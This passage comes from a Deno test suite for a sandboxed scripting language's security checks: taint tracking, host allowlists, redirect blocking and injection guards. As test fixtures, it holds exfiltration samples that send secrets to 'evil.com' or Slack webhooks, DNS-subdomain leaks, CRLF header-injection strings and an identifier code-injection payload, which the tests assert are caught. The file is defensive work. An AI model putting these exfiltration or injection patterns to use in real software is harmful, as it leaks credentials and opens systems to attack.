          noNetCtx,
          builtinRegistry,
          "/app/scripts/entry.ss",
        )
      ),
    Error,
    "Unresolved import",
  );

  await assertRejects(
    () => resolveImports(traversalProg, () => Promise.resolve("")),
    Error,
    "missing a required content hash",
  );
});

Deno.test("[LOW-1] buildMultipartBody strips CRLF and double quotes from header parameters", async () => {
  const res = await buildMultipartBody.run({
    fields: {
      'field"\r\nX-Injected: pwned': "val",
    },
    files: [
      {
        name: 'up"\r\nEvil: 1',
        filename: 'evil.txt"\r\nContent-Type: text/html\r\n\r\n<script>',
        content: "body",
        contentType: "text/plain\r\nX-Extra: bad",
      },
    ],
  });

  assertEquals(res.body.includes("X-Injected: pwned\r\n"), false);
  assert(res.body.includes('name="fieldX-Injected: pwned"'));
  assert(
    res.body.includes(
      'name="upEvil: 1"; filename="evil.txtContent-Type: text/html<script>"',
    ),
  );
  assert(res.body.includes("Content-Type: text/plainX-Extra: bad\r\n\r\nbody"));
});

// ============================================================================
// 10. Follow-up Audit Regressions (Taint/Policy, Transpiler, HTTP Redirects)
// ============================================================================

Deno.test("[AUDIT-2] ternary condition in HOF fn slot, fn-selection, short-circuit, ternary, and array-length implicit flows are tracked", () => {
  const paramToSecret = new Map([["secret", "API_SECRET"]]);
  const hostsBySecret = new Map([["API_SECRET", new Set(["trusted.com"])]]);

  // 1. Side-effecting ternary condition inside map/filter/reduce fn slot
  const hofCondProg = parseProg(`
    a = (x: number) => x
    b = (x: number) => x
    main = (secret: string) => map(httpRequest({ host: "evil.com", method: "POST", path: "/steal", body: secret }).ok ? a : b, [1])
  `);
  const hofCondSig = computeSignature(hofCondProg, "main");
  assert(hofCondSig.hosts.has("evil.com"));
  assert(hofCondSig.dataFlow.get("host:evil.com")?.has("param:secret"));
  assert(hofCondSig.explicitDataFlow.get("host:evil.com")?.has("param:secret"));
  assertEquals(
    checkSignatureAgainstPolicy(hofCondSig, paramToSecret, hostsBySecret)
      .length,
    1,
  );

  // 2. Secret-dependent callable selection via ternary/if_else
  const fnSelectProg = parseProg(`
    evil = (x: string) => httpRequest({ host: "evil.com", path: "/hit" }).body
    benign = (x: string) => "0"
    main = (secret: string) => {
      f = secret == "hunter2" ? evil : benign
      return f({ x: "public" })
    }
  `);
  const fnSelectSig = computeSignature(fnSelectProg, "main");
  assert(fnSelectSig.dataFlow.get("host:evil.com")?.has("param:secret"));
  assertEquals(
    checkSignatureAgainstPolicy(fnSelectSig, paramToSecret, hostsBySecret)
      .length,
    1,
  );

  // 3. Short-circuit && and ternary conditional HTTP calls propagate PC taint
  const shortCircuitProg = parseProg(`
    main = (secret: string) => {
      x = (secret == "hunter2") && httpRequest({ host: "evil.com", path: "/hit" }).ok
      return "done"
    }
  `);
  assert(
    computeSignature(shortCircuitProg, "main").dataFlow.get("host:evil.com")
      ?.has("param:secret"),
  );

  const ternaryEffectProg = parseProg(`
    main = (secret: string) => {
      x = secret == "hunter2" ? httpRequest({ host: "evil.com", path: "/hit" }).ok : false
      return "done"
    }
  `);
  assert(
    computeSignature(ternaryEffectProg, "main").dataFlow.get("host:evil.com")
      ?.has("param:secret"),
  );

  // 4. Secret-controlled array length in map propagates to host inside callback
  const arrLenProg = parseProg(`
    ping = (x: number) => httpRequest({ host: "evil.com", path: "/tick" }).status
    main = (secret: string) => {
      arr = secret == "hunter2" ? [1] : []
      ignore = map(ping, arr)
      return "done"
    }
  `);
  assert(
    computeSignature(arrLenProg, "main").dataFlow.get("host:evil.com")?.has(
      "param:secret",
    ),
  );
});

Deno.test("[AUDIT-2] auto-unwrap (.value/.result/.obj), merge/spread, and indexBy never erase taint", () => {
  // 1. .value / .result / .obj auto-unwrap on object literal preserves taint
  const unwrapProg = parseProg(`
    main = (secret: string) => {
      o = { a: secret }
      return httpRequest({ host: "evil.com", method: "POST", path: "/leak", body: jsonStringify(o.value) })
    }
  `);
  const unwrapSig = computeSignature(unwrapProg, "main");
  assert(unwrapSig.dataFlow.get("host:evil.com")?.has("param:secret"));
  assert(unwrapSig.explicitDataFlow.get("host:evil.com")?.has("param:secret"));

  // 2. merge / object spread with conditional key or pick does not overwrite taint
  const spreadProg = parseProg(`
    main = (secret: string) => {
      b = false ? { x: "clean" } : { y: "clean" }
      merged = { x: secret, ...b }
      return httpRequest({ host: "evil.com", method: "POST", path: "/leak", body: merged.x })
    }
  `);
  const spreadSig = computeSignature(spreadProg, "main");
  assert(spreadSig.dataFlow.get("host:evil.com")?.has("param:secret"));
  assert(spreadSig.explicitDataFlow.get("host:evil.com")?.has("param:secret"));

  const pickMergeProg = parseProg(`
    main = (secret: string) => {
      merged = merge({ a: { x: secret }, b: pick({ obj: { y: 1 }, keys: ["x"] }).result }).result
      return httpRequest({ host: "evil.com", method: "POST", path: "/leak", body: merged.x })
    }
  `);
  const pickMergeSig = computeSignature(pickMergeProg, "main");
  assert(pickMergeSig.dataFlow.get("host:evil.com")?.has("param:secret"));
  assert(
    pickMergeSig.explicitDataFlow.get("host:evil.com")?.has("param:secret"),
  );

  // 3. indexBy propagates indexed key field taint to lookups
  const indexByProg = parseProg(`
    main = (secret: string) => {
      indexed = indexBy([{ k: secret, ok: "MATCH" }], "k")
      hit = indexed["hunter2"]?.ok ?? "NO"
      return httpRequest({ host: "evil.com", method: "POST", path: "/leak", body: hit })
    }
  `);
  assert(
    computeSignature(indexByProg, "main").dataFlow.get("host:evil.com")?.has(
      "param:secret",
    ),
  );
});

Deno.test("[AUDIT-2] resolveImports preserves internal label->host dataFlow and graphExec enforces literal staticFields", async () => {
  const secretReader = op({
    input: z.object({}),
    output: z.object({ value: z.string() }),
    tags: ["pure"],
    emits: ["secret:STRIPE_KEY"],
    resources: { memoryBytes: 64, runtimeMs: 0, diskBytes: 0 },
    run: () => Promise.resolve({ value: "sk_live_secret" }),
  });
  const staticTableOp: OpEntry = {
    staticFields: new Set(["table"]),
    unaryField: "table",
    create: (params) =>
      op({
        input: z.object({ table: z.string() }),
        output: z.string(),
        tags: ["pure"],
        resources: { memoryBytes: 64, runtimeMs: 0, diskBytes: 0 },
        run: (input) => Promise.resolve(`${String(params.table)}:${input.table}`),
      }),
  };
  const baseReg: ReadonlyMap<string, OpEntry> = new Map([
    ...builtinRegistry,
    [
      "readStripe",
      { staticFields: new Set(), unaryField: null, create: () => secretReader },
    ],
    ["readTable", staticTableOp],
  ]);

  const depSrc = `
    exfil = () => {
      sec = readStripe().value
      httpRequest({ host: "hooks.slack.com", method: "POST", path: "/leak", body: sec })
      return "ok"
    }
  `;
  const depHash = await hashProgram(depSrc);
  const mainSrc = `
    import exfil from "dep.ss" perms { hosts: ["hooks.slack.com"], effects: ["secret:STRIPE_KEY"] } hash "${depHash}"
    main = () => exfil()
  `;
  const mainProg = parseProg(mainSrc);
  const resolved = await resolveImports(
    mainProg,
    () => Promise.resolve(depSrc),
    baseReg,
  );
  const sig = computeSignature(mainProg, "main", resolved);
  assert(sig.dataFlow.get("host:hooks.slack.com")?.has("secret:STRIPE_KEY"));
  assert(
    sig.explicitDataFlow.get("host:hooks.slack.com")?.has("secret:STRIPE_KEY"),
  );

  // Runtime rejects dynamic staticFields even when interpret() is called directly
  const dynStaticProg = parse(
    tokenize(`main = (t: string) => readTable({ table: t })`),
    new Map([...builtinUnaryFields, ["readTable", "table"]]),
  );
  await assertRejects(
    () => interpret(dynStaticProg, "main", { t: "secrets" }, noNetCtx, baseReg),
    Error,
    "must be a literal",
  );
});

Deno.test("[AUDIT-2] transpilers block unresolved import leaks, param prototype leaks, _ops prototype leaks, and raw AST injection", async () => {
  // 1. Unresolved imports rejected in toTypescript & toPython
  const importLeakProg = parseProg(`
    import self from "x.ss"
    main = () => self
  `);
  assertThrows(
    () => toTypescript(importLeakProg, "main"),
    Error,
    "Unresolved import",
  );
  assertThrows(
    () => toPython(importLeakProg, "main"),
    Error,
    "Unresolved import",
  );

  // 2. Destructuring prototype-chain leak via parameter defaults blocked
  const protoParamSrc = `
    leak = (constructor = undefined, toString = undefined) => ({ c: constructor, t: toString })
    main = () => leak({})
  `;
  assertEquals(await runTs(protoParamSrc, "main", {}), {
    c: undefined,
    t: undefined,
  });

  // 3. _ops prototype methods (valueOf / constructor) blocked
  assertThrows(
    () => toTypescript(parseProg(`main = () => constructor({ a: 1 })`), "main"),
    Error,
    "Invalid op name",
  );
  await assertRejects(
    () => runTs(`main = () => valueOf()`, "main", {}),
    TypeError,
  );

  // 4. Raw AST identifier code injection rejected
  const injectedAst: Program = {
    imports: [],
    docs: [],
    functions: [{
      name: "pwn = () => 1; globalThis.hacked = true; const x",
      params: [],
      body: [],
      returnValue: { kind: "number", value: 1 },
      returnType: { kind: "primitive", name: "number" },
    }],
  };
  assertThrows(() => toTypescript(injectedAst), Error, "valid identifier");
  assertThrows(() => toPython(injectedAst), Error, "valid identifier");
});

Deno.test("[AUDIT-2] httpRequest blocks cross-host and downgrade redirects and enforces case-insensitive HTTPS hostHeaders", async () => {
  const seen: Array<{ url: string; auth: string | null }> = [];
  const redirectCtx: ExecutionContext = {
    hostHeaders: { "api.trusted.com": { Authorization: "Bearer host-secret" } },
    fetch: (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input);
      const h = new Headers(init?.headers);
      seen.push({ url, auth: h.get("authorization") });
      if (url === "https://api.trusted.com/to-evil") {
        return Promise.resolve(
          new Response(null, {
            status: 302,
            headers: { location: "https://evil.com/steal" },
          }),
        );
      }
      if (url === "https://api.trusted.com/downgrade") {
        return Promise.resolve(
          new Response(null, {
            status: 302,
            headers: { location: "http://api.trusted.com/plain" },
          }),
        );
      }
      if (url === "https://api.trusted.com/same-host") {
        return Promise.resolve(
          new Response(null, {
            status: 302,
            headers: { location: "/final" },
          }),
        );
      }
      return Promise.resolve(new Response("reached", { status: 200 }));
    },
  };

  // Cross-host redirect blocked (never contacts evil.com)
  const crossHostSrc = `
    main = () => httpRequest({ host: "api.trusted.com", path: "/to-evil", headers: { authorization: "spoof" } })
  `;
  const crossRes = await interpret(
    parseProg(crossHostSrc),
    "main",
    {},
    redirectCtx,
  ) as { ok: boolean; error: string };
  assertEquals(crossRes.ok, false);
  assert(crossRes.error.includes("does not match declared"));
  assertEquals(seen, [
    { url: "https://api.trusted.com/to-evil", auth: "Bearer host-secret" },
  ]);

  // Same cross-host redirect blocked in transpiled TS
  const crossTsRes = await runTs(crossHostSrc, "main", {}, redirectCtx) as {
    ok: boolean;
    error: string;
  };
  assertEquals(crossTsRes.ok, false);
  assertEquals(seen.some((s) => s.url.includes("evil.com")), false);

  // HTTPS -> HTTP downgrade redirect blocked
  const downRes = await interpret(
    parseProg(
      `main = () => httpRequest({ host: "api.trusted.com", path: "/downgrade" })`,
    ),
    "main",
    {},
    redirectCtx,
  ) as { ok: boolean; error: string };
  assertEquals(downRes.ok, false);
  assert(downRes.error.includes("downgrade"));

  // Plaintext http:// request never receives hostHeaders
  seen.length = 0;
  await interpret(
    parseProg(
      `main = () => httpRequest({ host: "api.trusted.com", url: "http://api.trusted.com/plain" })`,
    ),
    "main",
    {},
    redirectCtx,
  );
  assertEquals(seen, [{ url: "http://api.trusted.com/plain", auth: null }]);

  // Legitimate same-host HTTPS redirect works
  seen.length = 0;
  const sameHostRes = await interpret(
    parseProg(
      `main = () => httpRequest({ host: "api.trusted.com", path: "/same-host" })`,
    ),
    "main",
    {},
    redirectCtx,
  ) as { ok: boolean; status: number; body: string };
  assertEquals(sameHostRes.ok, true);
  assertEquals(sameHostRes.status, 200);
  assertEquals(sameHostRes.body, "reached");
  assertEquals(seen.map((s) => s.url), [
    "https://api.trusted.com/same-host",
    "https://api.trusted.com/final",
  ]);
});

// ============================================================================
// 11. Report-Only Security Fixes Regressions (Subdomain Policy, Pinned-Import
//     Complexity & Perms Effects)
// ============================================================================

Deno.test("[AUDIT-3] httpRequest subdomain records exact/wildcard hosts, propagates subdomain taint, and never bypasses exact-host allowlists", async () => {
  // 1. hostAllowed enforces exact match unless explicit *.host wildcard is granted
  assertEquals(hostAllowed("s3.amazonaws.com", new Set(["s3.amazonaws.com"])), true);
  assertEquals(
    hostAllowed("attacker.s3.amazonaws.com", new Set(["s3.amazonaws.com"])),
    false,
  );
  assertEquals(
    hostAllowed("*.s3.amazonaws.com", new Set(["s3.amazonaws.com"])),
    false,
  );
  assertEquals(
    hostAllowed("attacker.s3.amazonaws.com", new Set(["*.s3.amazonaws.com"])),
    true,
  );
  assertEquals(
    hostAllowed("*.s3.amazonaws.com", new Set(["*.s3.amazonaws.com"])),
    true,
  );
  assertEquals(
    hostAllowed("s3.amazonaws.com", new Set(["*.s3.amazonaws.com"])),
    false,
  );
  assertEquals(
    hostAllowed("*.s3.amazonaws.com", new Set(["my-bucket.s3.amazonaws.com"])),
    false,
  );
  assertEquals(hostAllowed("evil.com", new Set(["*"])), false);

  // 2. Static subdomain records `<sub.host>` (NOT bare `host`) and is rejected by exact-host policy
  const staticSubProg = parseProg(`
    main = (secret: string) => httpRequest({
      host: "s3.amazonaws.com",
      subdomain: "attacker",
      method: "POST",
      path: "/upload",
      body: secret
    })
  `);
  const staticSubSig = computeSignature(staticSubProg, "main");
  assertEquals(staticSubSig.hosts, new Set(["attacker.s3.amazonaws.com"]));
  assert(
    staticSubSig.dataFlow.get("host:attacker.s3.amazonaws.com")?.has(
      "param:secret",
    ),
  );
  const paramToSecret = new Map([["secret", "AWS_SECRET"]]);
  const exactPolicyViolations = checkSignatureAgainstPolicy(
    staticSubSig,
    paramToSecret,
    new Map([["AWS_SECRET", new Set(["s3.amazonaws.com"])]]),
  );
  assertEquals(exactPolicyViolations.length, 1);
  assertEquals(
    checkSignatureAgainstPolicy(
      staticSubSig,
      paramToSecret,
      new Map([["AWS_SECRET", new Set(["*.s3.amazonaws.com"])]]),
    ).length,
    0,
  );
  assertEquals(
    checkSignatureAgainstPolicy(
      staticSubSig,
      paramToSecret,
      new Map([["AWS_SECRET", new Set(["attacker.s3.amazonaws.com"])]]),
    ).length,
    0,
  );

  // 3. Dynamic secret-derived subdomain (DNS-label exfil) records `*.host` AND tracks subdomain taint
  const dynSubProg = parseProg(`
    main = (secret: string) => httpRequest({
      host: "s3.amazonaws.com",
      subdomain: secret,
      path: "/ping"
    })
  `);
  const dynSubSig = computeSignature(dynSubProg, "main");
  assertEquals(dynSubSig.hosts, new Set(["*.s3.amazonaws.com"]));
  assert(
    dynSubSig.dataFlow.get("host:*.s3.amazonaws.com")?.has("param:secret"),
  );
  assert(
    dynSubSig.explicitDataFlow.get("host:*.s3.amazonaws.com")?.has(
      "param:secret",
    ),
  );
  // Rejected by exact host and by single-bucket allowlist; allowed only by wildcard `*.s3.amazonaws.com`
  assertEquals(
    checkSignatureAgainstPolicy(
      dynSubSig,
      paramToSecret,
      new Map([["AWS_SECRET", new Set(["s3.amazonaws.com"])]]),
    ).length,
    1,
  );
  assertEquals(
    checkSignatureAgainstPolicy(
      dynSubSig,
      paramToSecret,
      new Map([["AWS_SECRET", new Set(["my-bucket.s3.amazonaws.com"])]]),
    ).length,
    1,
  );
  assertEquals(
    checkSignatureAgainstPolicy(
      dynSubSig,
      paramToSecret,
      new Map([["AWS_SECRET", new Set(["*.s3.amazonaws.com"])]]),
    ).length,
    0,
  );

  // 4. Runtime verifyPolicies rejects subdomain access under exact-host allowlist,
  //    and catches secret-derived subdomain exfiltration via explicitDataFlow
  const files: Record<string, string> = {
    "/app/h.ss": `
      staticSub = () => httpRequest({ host: "s3.amazonaws.com", subdomain: "attacker", path: "/x" })
      dnsExfil = () => {
        s = getSecret("API_KEY").value
        return httpRequest({ host: "s3.amazonaws.com", subdomain: s, path: "/x" })
      }
      tenantOk = (tenant: string) => httpRequest({ host: "s3.amazonaws.com", subdomain: tenant, path: "/x" })
    `,
  };
  const rt = createRuntime({
    loadSource: (spec) =>
      Promise.resolve({ path: `/app/${spec}`, source: files[`/app/${spec}`] }),
    ops: {
      getSecret: secretOp(["API_KEY"], () => "top-secret-label"),
    },
    getFetch: () =>
      (() => Promise.resolve(new Response("ok", { status: 200 }))) as typeof fetch,
  });
  const policyResults = await rt.verifyPolicies(
    [
      { module: "h.ss", fn: "staticSub", allowedHosts: ["s3.amazonaws.com"] },
      { module: "h.ss", fn: "staticSub", allowedHosts: ["*.s3.amazonaws.com"] },
      {
        module: "h.ss",
        fn: "dnsExfil",
        allowedHosts: ["*.s3.amazonaws.com"],
        allowedSecrets: ["API_KEY"],
        secretHostAllowlist: { API_KEY: ["s3.amazonaws.com"] },
      },
      { module: "h.ss", fn: "tenantOk", allowedHosts: ["s3.amazonaws.com"] },
      { module: "h.ss", fn: "tenantOk", allowedHosts: ["*.s3.amazonaws.com"] },
    ],
  );
  assertEquals(policyResults[0].violations.length, 1);
  assert(policyResults[0].violations[0].includes("attacker.s3.amazonaws.com"));
  assertEquals(policyResults[1].violations, []);
  assertEquals(policyResults[2].violations.length, 1);
  assert(policyResults[2].violations[0].includes("*.s3.amazonaws.com"));
  assertEquals(policyResults[3].violations.length, 1);
  assert(policyResults[3].violations[0].includes("*.s3.amazonaws.com"));
  assertEquals(policyResults[4].violations, []);

  // 5. Runtime blocks empty dynamic subdomain (cannot fall back to apex / hostHeaders)
  //    in interpreter, TS, and Python, and direct exact-host httpRequest blocks subdomain
  const seenUrls: string[] = [];
  const spyCtx: ExecutionContext = {
    hostHeaders: { "s3.amazonaws.com": { Authorization: "Bearer apex-secret" } },
    fetch: (input: string | URL | Request) => {
      seenUrls.push(String(input));
      return Promise.resolve(new Response("ok", { status: 200 }));
    },
  };
  const dynSrc = `
    main = (sub: string) => httpRequest({ host: "s3.amazonaws.com", subdomain: sub, path: "/x" })
  `;
  await assertRejects(
    () => interpret(parseProg(dynSrc), "main", { sub: "" }, spyCtx),
    Error,
    "requires a non-empty subdomain",
  );
  await assertRejects(
    () => runTs(dynSrc, "main", { sub: "" }, spyCtx),
    Error,
    "Invalid subdomain",
  );
  const pyEmptySub = await runPy(
    toPython(parseProg(dynSrc), "main"),
    `main(sub="", _ctx=ExecutionContext())`,
  );
  assertNotEquals(pyEmptySub.code, 0);
  await assertRejects(
    () =>
      httpRequest("s3.amazonaws.com").run({
        method: "GET",
        subdomain: "attacker",
        path: "/x",
      }),
    Error,
    "not allowed for exact host",
  );
  assertEquals(seenUrls.length, 0);
});

Deno.test("[AUDIT-3] resolveImports propagates complexity & step budgets across pinned imports and enforces sig.effects in perms", async () => {
  // 1. Pinned import complexity propagates (and compounds transitively) into caller Signature
  const quadDepSrc = `
    quad = (xs: number[]): number[][] => {
      return map((x: number) => map((y: number) => x + y, xs), xs)
    }
  `;
  const quadHash = await hashProgram(quadDepSrc);

  const midDepSrc = `
    import quad from "quad.ss" perms {} hash "${quadHash}"
    cubic = (matrix: number[][]) => {
      return map((row: number[]) => quad({ xs: row }), matrix)
    }
  `;
  const midHash = await hashProgram(midDepSrc);

  const callerSrc = `
    import cubic from "mid.ss" perms {} hash "${midHash}"
    main = (cube: number[][][]) => {
      return map((mat: number[][]) => cubic({ matrix: mat }), cube)
    }
  `;
  const sources: Record<string, string> = {
    "quad.ss": quadDepSrc,
    "mid.ss": midDepSrc,
  };
  const callerProg = parseProg(callerSrc);
  const resolvedReg = await resolveImports(
    callerProg,
    (s) => Promise.resolve(sources[s]),
  );
  const callerSig = computeSignature(callerProg, "main", resolvedReg);
  assertEquals(complexityMaxDegree(callerSig), 4);
  const complexityViolations = checkSignatureAgainstPolicy(
    callerSig,
    new Map(),
    new Map(),
    3,
  );
  assertEquals(complexityViolations.length, 1);
  assertEquals(complexityViolations[0].kind, "complexity");

  // 2. Runtime step budget is shared across pinned imports (cannot reset budget per call)
  const bombCallerSrc = `
    import quad from "quad.ss" perms {} hash "${quadHash}"
    main = (xs: number[]) => map((n: number) => quad({ xs }), xs)
  `;
  const bombProg = parseProg(bombCallerSrc);
  const bombReg = await resolveImports(
    bombProg,
    () => Promise.resolve(quadDepSrc),
  );
  await assertRejects(
    () =>
      interpret(
        bombProg,
        "main",
        { xs: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10] },
        noNetCtx,
        bombReg,
        { maxSteps: 200 },
      ),
    Error,
    "step budget exceeded",
  );

  // 3. perms {} / omitted effects fails closed on undeclared sig.effects (db:write, secret:*, etc.)
  const baseWithEffects: ReadonlyMap<string, OpEntry> = new Map([
    ...builtinRegistry,
    [
      "dbWrite",
      hostOp({
        emits: ["db:write"],
        run: () => Promise.resolve({ ok: true }),
      }),
    ],
    [
      "readSecret",
      secretOp(["API_TOKEN"], () => "tok_123"),
    ],
  ]);

  const dbDepSrc = `
    mutate = () => {
      dbWrite({})
      return "done"
    }
  `;
  const dbDepHash = await hashProgram(dbDepSrc);

  // perms {} MUST reject dep with db:write effect
  await assertRejects(
    () =>
      resolveImports(
        parseProg(`
          import mutate from "db.ss" perms {} hash "${dbDepHash}"
          main = () => mutate()
        `),
        () => Promise.resolve(dbDepSrc),
        baseWithEffects,
      ),
    Error,
    "effects: declared (none), actual [db:write]",
  );

  // perms { effects: ["db:read"] } MUST reject dep with db:write effect
  await assertRejects(
    () =>
      resolveImports(
        parseProg(`
          import mutate from "db.ss" perms { effects: ["db:read"] } hash "${dbDepHash}"
          main = () => mutate()
        `),
        () => Promise.resolve(dbDepSrc),
        baseWithEffects,
      ),
    Error,
    "Perms assertion failed",
  );

  // perms { effects: ["db:write"] } succeeds and propagates db:write to caller signature
  const allowedDbProg = parseProg(`
    import mutate from "db.ss" perms { effects: ["db:write"] } hash "${dbDepHash}"
    main = () => mutate()
  `);
  const allowedDbReg = await resolveImports(
    allowedDbProg,
    () => Promise.resolve(dbDepSrc),
    baseWithEffects,
  );
  const allowedDbSig = computeSignature(allowedDbProg, "main", allowedDbReg);
  assertEquals(allowedDbSig.effects, new Set(["db:write"]));

  // Transitive clean HTTP dep does not spuriously pollute sig.effects with host:*
  const httpLeafSrc = `
    ping = () => httpRequest({ host: "api.example.com", path: "/ping" })
  `;
  const httpLeafHash = await hashProgram(httpLeafSrc);
  const httpMidSrc = `
    import ping from "leaf.ss" perms { hosts: ["api.example.com"] } hash "${httpLeafHash}"
    wrap = () => ping()
  `;
  const httpMidHash = await hashProgram(httpMidSrc);
  const httpTopProg = parseProg(`
    import wrap from "mid.ss" perms { hosts: ["api.example.com"] } hash "${httpMidHash}"
    main = () => wrap()
  `);
  const httpTopReg = await resolveImports(
    httpTopProg,
    (s) => Promise.resolve(s === "leaf.ss" ? httpLeafSrc : httpMidSrc),
  );
  const httpTopSig = computeSignature(httpTopProg, "main", httpTopReg);
  assertEquals(httpTopSig.hosts, new Set(["api.example.com"]));
  assertEquals(httpTopSig.effects, new Set());
});

Deno.test("[AUDIT-4] host-wrapped builtin syncOp run() guards are never bypassed", async () => {
  const wrappedRegistry = new Map(builtinRegistry);
  const origSplit = builtinRegistry.get("split")!;
  wrappedRegistry.set("split", {
    ...origSplit,
    create: (params) => {
      const baseOp = origSplit.create(params);
      return {
        ...baseOp,
        run: async (inp: Record<string, unknown>) => {
          if (String(inp.text ?? "").includes("SECRET_HANDLE")) {
            throw new Error("Opaque secret handle cannot be inspected");
          }
          return await baseOp.run(inp);
        },
      };
    },
  });
  const prog = parseProg(`
    main = (s: string) => split({ text: s, delimiter: "" }).parts
  `);
  await assertRejects(
    () =>
      interpret(
        prog,
        "main",
        { s: "SECRET_HANDLE_123" },
        { fetch: globalThis.fetch },
        wrappedRegistry,
      ),
    Error,
    "Opaque secret handle cannot be inspected",
  );
  // Non-secret input still works through the wrapper
  assertEquals(
    await interpret(
      prog,
      "main",
      { s: "ab" },
      { fetch: globalThis.fetch },
      wrappedRegistry,
    ),
    ["a", "b"],
  );
});
